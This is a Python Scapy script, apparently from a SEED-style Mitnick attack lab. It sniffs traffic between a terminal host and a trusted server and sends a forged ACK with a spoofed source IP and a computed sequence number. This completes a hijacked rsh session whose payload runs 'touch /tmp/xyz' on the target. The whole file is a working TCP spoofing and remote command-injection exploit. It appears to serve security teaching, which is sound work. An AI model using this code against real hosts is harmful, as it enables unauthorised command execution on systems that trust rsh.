from scapy.all import *

# IP roles
x_ip = "10.0.2.5"
srv_ip = "10.0.2.6"

init_seq = 0x1000
back_conn_port = 1022
rsh_payload = f"{back_conn_port}\x00seed\x00seed\x00touch /tmp/xyz\x00"
data_len = len(rsh_payload)
spoofed_seq = init_seq + 1 + data_len

# Infer null byte using packet length instead of disallowed Raw payload
def ack_if_null_byte(pkt):
    if pkt.haslayer(IP) and pkt.haslayer(TCP):
        ip_layer = pkt[IP]
        tcp_layer = pkt[TCP]

        ip_total_len = ip_layer.len
        ip_hdr_len = ip_layer.ihl * 4
        tcp_hdr_len = tcp_layer.dataofs * 4

        payload_len = ip_total_len - ip_hdr_len - tcp_hdr_len

        # Null byte will have 1-byte payload
        if payload_len == 1:
            print("[+] Likely null byte detected (payload length = 1), sending ACK...")

            ip = IP(src=srv_ip, dst=x_ip)
            tcp = TCP(
                sport=1023,
                dport=514,
                flags='A',
                seq=spoofed_seq,
                ack=tcp_layer.seq + 1
            )
            send(ip / tcp, verbose=1)
            print("[+] Spoofed ACK sent.")

# BPF filter remains the same
filter_str = f"tcp and src host {x_ip} and dst host {srv_ip} and dst port 1023"

print("[*] Waiting for TCP packet with null byte (inferred via payload length)...")
sniff(filter=filter_str, prn=ack_if_null_byte, iface="enp0s3", store=0, count=1)

